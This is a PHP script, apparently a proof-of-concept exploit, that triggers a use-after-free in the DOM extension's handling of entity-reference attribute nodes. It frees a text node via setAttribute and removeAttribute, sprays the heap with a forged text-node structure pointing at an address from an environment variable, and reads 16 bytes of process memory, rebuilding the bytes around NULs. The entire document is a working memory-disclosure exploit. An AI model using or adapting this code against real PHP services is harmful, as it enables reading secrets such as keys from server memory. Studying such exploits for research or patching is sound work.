<?php
error_reporting(0);
register_shutdown_function(function() { exit(0); });

$addr_str = getenv('READ_TARGET_ADDR');
if ($addr_str === false) exit(1);
$target = intval($addr_str, 16);

$sd = new DOMDocument();
$sd->loadXML('<s/>');
$sn = $sd->createTextNode('x');
$sd->documentElement->appendChild($sn);

$doc = new DOMDocument();
$doc->loadXML('<!DOCTYPE root [<!ENTITY e "X">]><root attr="a&e;b"/>');
$child = $doc->documentElement->getAttributeNode('attr')->lastChild;

// FREE: setAttribute frees entity ref children including "b" text node
$doc->documentElement->setAttribute('attr', '');

// RE-FREE: removeAttribute frees the new text node sitting at "b"'s address
$doc->documentElement->removeAttribute('attr');

// Initial spray to hit use_site
$spray = str_repeat("\x00", 119);
$spray[8] = "\x03";   // type = XML_TEXT_NODE (3)
$spray[40] = "\x01";  // parent = non-NULL (prevent free)
$addr_bytes = pack("P", $target);
for ($i = 0; $i < 8; $i++) {
    $spray[80 + $i] = $addr_bytes[$i];
}
$sn->nodeValue = $spray;

// USE: nodeType hits use_site at node.c:239 (stale_ptr_hits)
$child->nodeType;

// READ: re-spray with offset to skip NUL bytes in the secret
// xmlStrdup reads C strings (NUL-terminated), so NUL bytes truncate the read.
// Re-spray content pointer past each NUL to reconstruct the full 16-byte secret.
$secret = '';
$offset = 0;
while ($offset < 16) {
    $spray = str_repeat("\x00", 119);
    $spray[8] = "\x03";
    $spray[40] = "\x01";
    $addr_bytes = pack("P", $target + $offset);
    for ($i = 0; $i < 8; $i++) {
        $spray[80 + $i] = $addr_bytes[$i];
    }
    $sn->nodeValue = $spray;

    $val = $child->nodeValue;
    if ($val === null || strlen($val) === 0) {
        $secret .= "\x00";
        $offset++;
    } else {
        $chunk = substr($val, 0, 16 - $offset);
        $secret .= $chunk;
        $offset += strlen($chunk);
        if ($offset < 16) {
            $secret .= "\x00";
            $offset++;
        }
    }
}
echo bin2hex(substr($secret, 0, 16));
